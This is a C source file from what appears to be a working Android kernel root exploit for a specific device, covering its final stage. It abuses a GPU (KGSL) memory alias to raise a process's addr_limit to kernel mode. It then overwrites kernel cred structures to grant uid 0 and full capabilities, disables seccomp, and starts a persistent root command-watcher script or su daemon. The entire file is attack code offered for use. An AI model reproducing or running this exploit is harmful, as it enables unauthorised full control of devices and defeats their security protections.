/*
 * A002SO root endgame: the child owns the credential write.
 *
 * The parent raises the selected child's addr_limit to KERNEL_DS through the
 * KGSL alias.  With UAO, that child's read() then lands in kernel memory, so
 * it zeroes the uid/gid block of its own cred and fills the capability sets.
 * A second, still USER_DS child gets its real_cred/cred pointed at the rooted
 * cred and execs the watcher; the first child parks to keep that cred alive.
 */
#define _GNU_SOURCE
#include "addr_limit_route.h"

#include <errno.h>
#include <fcntl.h>
#include <signal.h>
#include <stdio.h>
#include <string.h>
#include <sys/mman.h>
#include <sys/prctl.h>
#include <sys/stat.h>
#include <stdlib.h>
#include <unistd.h>

#include "offset.h"
#include "target_profile.h"
#include "su_runtime.h"

/* cred layout: uid..fsgid at 0x04, cap_inheritable..cap_bset at 0x28. */
#define CRED_UID_BLOCK_LEN 0x20
#define CRED_CAP_BLOCK_OFF 0x28
#define CRED_CAP_BLOCK_LEN 0x28

#ifdef AUTOROOT_APP
#define ROOT_TMP "/data/data/com.t790w.autoroot/files"
#else
#define ROOT_TMP "/data/local/tmp"
#endif
#define WATCHER ROOT_TMP "/rs"

struct addr_limit_state {
    volatile uint64_t cred;
    volatile int shell_go;
    volatile int root_done;
    volatile int root_stage;
    volatile int ref_go;
    volatile int ref_done;
};

static struct addr_limit_state *g_state;
static int g_state_count;
static const struct target_profile *g_profile;
static int g_zero_fd = -1;
static int g_caps_fd = -1;
#ifdef AUTOROOT_APP
static int g_ref_fd = -1;
static int g_ref_check_fd = -1;

static int detach_from_app_cgroup(void) {
    int fd = open("/acct/cgroup.procs", O_WRONLY | O_CLOEXEC);
    if (fd < 0) return -1;
    char pid[32];
    int length = snprintf(pid, sizeof(pid), "%d\n", getpid());
    ssize_t written = write(fd, pid, (size_t)length);
    int error = errno;
    close(fd);
    errno = error;
    return written == length ? 0 : -1;
}
#endif

int addr_limit_prepare(const struct target_profile *profile, int children) {
    if (!profile || children <= 0) {
        errno = EINVAL;
        return -1;
    }
    g_state = mmap(NULL, sizeof(*g_state) * (size_t)children,
                   PROT_READ | PROT_WRITE, MAP_SHARED | MAP_ANONYMOUS, -1, 0);
    if (g_state == MAP_FAILED) {
        g_state = NULL;
        return -1;
    }
    memset(g_state, 0, sizeof(*g_state) * (size_t)children);
    g_state_count = children;
    g_profile = profile;

    static const char script[] =
        "#!/system/bin/sh\n"
        "id > " ROOT_TMP "/root_id 2>&1\n"
        "getenforce >> " ROOT_TMP "/root_id 2>&1\n"
        "while true; do\n"
        "  if [ -s " ROOT_TMP "/cmd2 ]; then\n"
        "    /system/bin/cp " ROOT_TMP "/cmd2 " ROOT_TMP "/run2\n"
        "    : > " ROOT_TMP "/cmd2\n"
        "    /system/bin/sh " ROOT_TMP "/run2 >> " ROOT_TMP "/out2 2>&1\n"
        "  fi\n"
        "  /system/bin/sleep 1\n"
        "done\n";
    int fd = open(ROOT_TMP "/zeros", O_WRONLY | O_CREAT | O_TRUNC, 0666);
    if (fd >= 0) {
        char zeros[64] = {0};
        (void)!write(fd, zeros, sizeof(zeros));
        close(fd);
    }
    fd = open(ROOT_TMP "/caps", O_WRONLY | O_CREAT | O_TRUNC, 0666);
    if (fd >= 0) {
        unsigned char caps[CRED_CAP_BLOCK_LEN];
        memset(caps, 0xff, sizeof(caps));
        (void)!write(fd, caps, sizeof(caps));
        close(fd);
    }
    fd = open(WATCHER, O_WRONLY | O_CREAT | O_TRUNC, 0777);
    if (fd >= 0) {
        (void)!write(fd, script, sizeof(script) - 1);
        close(fd);
        (void)chmod(WATCHER, 0777);
    }
    g_zero_fd = open(ROOT_TMP "/zeros", O_RDONLY);
    g_caps_fd = open(ROOT_TMP "/caps", O_RDONLY);
    if (g_zero_fd < 0 || g_caps_fd < 0) {
        perror("open addr_limit helpers");
        return -1;
    }
#ifdef AUTOROOT_APP
    g_ref_fd = open(ROOT_TMP "/cred_ref", O_RDWR | O_CREAT | O_TRUNC, 0600);
    g_ref_check_fd = open(ROOT_TMP "/cred_ref_check",
                          O_RDWR | O_CREAT | O_TRUNC, 0600);
    if (g_ref_fd < 0 || g_ref_check_fd < 0) {
        perror("open credential reference helpers");
        return -1;
    }
#endif
    return 0;
}

void addr_limit_child(int idx) {
    if (!g_state || !g_profile || idx < 0 || idx >= g_state_count)
        _exit(1);
    /* The rooted child must outlive the exploit process. */
    (void)prctl(PR_SET_PDEATHSIG, 0, 0, 0, 0);
    uint64_t cred = g_state[idx].cred;
    if (!cred) _exit(1);
    if (g_zero_fd >= 0) {
        lseek(g_zero_fd, 0, SEEK_SET);
        (void)!read(g_zero_fd,
                    (void *)(uintptr_t)(cred + g_profile->cred_ids),
                    CRED_UID_BLOCK_LEN);
    }
    if (g_caps_fd >= 0) {
        lseek(g_caps_fd, 0, SEEK_SET);
        (void)!read(g_caps_fd,
                    (void *)(uintptr_t)(cred + CRED_CAP_BLOCK_OFF),
                    CRED_CAP_BLOCK_LEN);
    }
#ifdef AUTOROOT_APP
    if (detach_from_app_cgroup() < 0) _exit(1);
    if (!g_state[idx].shell_go) {
        lseek(g_ref_check_fd, 0, SEEK_SET);
        if (write(g_ref_check_fd, (void *)(uintptr_t)cred,
                  sizeof(uint32_t)) != (ssize_t)sizeof(uint32_t))
            _exit(1);
    }
#endif
    g_state[idx].root_stage = (getuid() == 0 && geteuid() == 0) ? 1 : 0;
    g_state[idx].root_done = 1;
    __sync_synchronize();
#ifdef AUTOROOT_APP
    if (!g_state[idx].shell_go) {
        while (!g_state[idx].ref_go) usleep(1000);
        lseek(g_ref_fd, 0, SEEK_SET);
        if (read(g_ref_fd, (void *)(uintptr_t)cred, sizeof(uint32_t)) !=
            (ssize_t)sizeof(uint32_t))
            _exit(1);
        lseek(g_ref_check_fd, sizeof(uint32_t), SEEK_SET);
        if (write(g_ref_check_fd, (void *)(uintptr_t)cred,
                  sizeof(uint32_t)) != (ssize_t)sizeof(uint32_t))
            _exit(1);
        g_state[idx].ref_done = 1;
        __sync_synchronize();
    }
#endif
    if (g_state[idx].shell_go) {
#ifdef AUTOROOT_APP
        if (su_runtime_prepare() < 0) _exit(126);
        su_runtime_start_daemon(NULL);
        _exit(127);
#else
        char *argv[] = { (char *)WATCHER, NULL };
        char *envp[] = { NULL };
        execve(WATCHER, argv, envp);
        _exit(127);
#endif
    }
#ifdef AUTOROOT_APP
    /* Keep package force-stop from killing the credential anchor. */
    (void)setsid();
#endif
    for (;;) pause();
}

static int wait_root_done(int idx) {
    for (int i = 0; i < 200; i++) {
        __sync_synchronize();
        if (g_state[idx].root_done) return 0;
        usleep(10000);
    }
    return -1;
}

#ifdef AUTOROOT_APP
static int add_shell_cred_reference(int idx) {
    uint32_t before = 0;
    if (pread(g_ref_check_fd, &before, sizeof(before), 0) !=
            (ssize_t)sizeof(before) || before < 2 || before > 1024) {
        errno = EPROTO;
        return -1;
    }
    uint32_t references = before + 2;
    if (pwrite(g_ref_fd, &references, sizeof(references), 0) !=
        (ssize_t)sizeof(references))
        return -1;
    g_state[idx].ref_go = 1;
    __sync_synchronize();
    for (int i = 0; i < 200 && !g_state[idx].ref_done; i++)
        usleep(10000);
    uint32_t after = 0;
    if (!g_state[idx].ref_done ||
        pread(g_ref_check_fd, &after, sizeof(after), sizeof(before)) !=
            (ssize_t)sizeof(after) || after != references) {
        errno = ETIMEDOUT;
        return -1;
    }
    printf("[+] credential references %u -> %u\n", before, after);
    return 0;
}
#endif

int addr_limit_run(struct addr_limit_host *host,
                   const struct addr_limit_task *candidates,
                   size_t candidate_count,
                   struct addr_limit_task *root_out) {
    if (!host || !host->profile || !candidates || !candidate_count ||
        !host->gpu_read || !host->gpu_write || !host->write_addr_limit ||
        !host->find_tasks || !host->task_is_root || !host->env_flag ||
        !host->release || !root_out) {
        errno = EINVAL;
        return -1;
    }
    const struct target_profile *profile = host->profile;
    const struct addr_limit_task *anchor = &candidates[0];

    /* cpu_context.sp needs the task's own kernel VA; the mapped page is a
     * KGSL alias, so take it from group_leader (single-threaded child). */
    uint64_t task_kva = 0;
    uint32_t gl[2] = {0};
    if (host->gpu_read(host->opaque, anchor->page + profile->task_group_leader,
                       gl, 2) == 0) {
        uint64_t value = ((uint64_t)gl[1] << 32) | gl[0];
        if ((value & 0xffff000000000000ULL) == 0xffff000000000000ULL &&
            !(value & 7ULL))
            task_kva = value;
    }
    if (host->env_flag("SEC_PERMISSIVE", 1)) {
        if (!task_kva || !host->perm_arm)
            fprintf(stderr, "[-] no group_leader kva; permissive skipped\n");
        else
            (void)host->perm_arm(host->opaque, anchor, task_kva,
                                 host->env_flag("SEC_PERM_TRIGGER", 1));
    }

    if (host->write_addr_limit(host->opaque, anchor->page, UINT64_MAX) < 0) {
        perror("set child addr_limit=KERNEL_DS");
        return -1;
    }
    printf("[*] child pid=%d addr_limit=KERNEL_DS, waking it\n", anchor->pid);
    g_state[anchor->idx].cred = anchor->cred;
    __sync_synchronize();
    host->release(host->opaque, anchor->idx);
    if (wait_root_done(anchor->idx) < 0 ||
        g_state[anchor->idx].root_stage != 1) {
        fprintf(stderr, "[-] child %d did not become root\n", anchor->pid);
        return -1;
    }
#ifdef AUTOROOT_APP
    if (add_shell_cred_reference(anchor->idx) < 0) {
        perror("add shell credential reference");
        return -1;
    }
    if (host->write_addr_limit(host->opaque, anchor->page,
                               profile->user_ds) < 0) {
        perror("restore child addr_limit=USER_DS");
        return -1;
    }
    printf("[+] child %d addr_limit=USER_DS\n", anchor->pid);
#endif
    if (host->task_is_root(anchor->pid) < 0) {
        fprintf(stderr, "[-] child %d lost its root credentials\n", anchor->pid);
        return -1;
    }
    printf("[+] child %d is uid/euid 0 with full caps\n", anchor->pid);

    const struct addr_limit_task *shell = NULL;
    for (size_t i = 0; i < candidate_count; i++)
        if (candidates[i].pid != anchor->pid) { shell = &candidates[i]; break; }
    struct addr_limit_task rescan[16];
    size_t rescan_count = 0;
    if (!shell &&
        host->find_tasks(host->opaque, rescan, 16, &rescan_count) == 0) {
        for (size_t i = 0; i < rescan_count; i++)
            if (rescan[i].pid != anchor->pid) { shell = &rescan[i]; break; }
    }
    if (!shell) {
        fprintf(stderr, "[-] no second child for the root shell\n");
        return -1;
    }

    uint32_t cred_words[2] = {
        (uint32_t)anchor->cred, (uint32_t)(anchor->cred >> 32)
    };
    if (host->gpu_write(host->opaque,
                        shell->page + profile->task_real_cred,
                        cred_words, 2) < 0 ||
        host->gpu_write(host->opaque, shell->page + profile->task_cred,
                        cred_words, 2) < 0) {
        perror("share the rooted cred with the shell child");
        return -1;
    }
    printf("[*] shell child pid=%d shares cred %016llx, exec rs\n",
           shell->pid, (unsigned long long)anchor->cred);
    g_state[shell->idx].cred = anchor->cred;
    g_state[shell->idx].shell_go = 1;
#ifdef AUTOROOT_APP
    if (profile->task_seccomp) {
        uint32_t seccomp_mode = 0;
        if (host->gpu_write(host->opaque,
                            shell->page + profile->task_seccomp,
                            &seccomp_mode, 1) < 0) {
            perror("disable root daemon seccomp");
            return -1;
        }
    }
#endif
    __sync_synchronize();
    host->release(host->opaque, shell->idx);

#ifdef AUTOROOT_APP
    if (su_runtime_wait_ready(15000) < 0) {
        perror("wait for root su service");
        return -1;
    }
    printf("[+] root su service ready\n");
#else
    for (int i = 0; i < 500; i++) {
        if (access(ROOT_TMP "/root_id", F_OK) == 0) break;
        usleep(10000);
    }
    printf("[*] root_id:\n");
    (void)!system("/system/bin/cat " ROOT_TMP "/root_id 2>&1");
    (void)!system("echo 'id; getenforce' > " ROOT_TMP "/cmd2 2>/dev/null");
    sleep(2);
    printf("[*] root shell output:\n");
    (void)!system("/system/bin/cat " ROOT_TMP "/out2 2>&1");
#endif
    *root_out = *anchor;
    return 0;
}
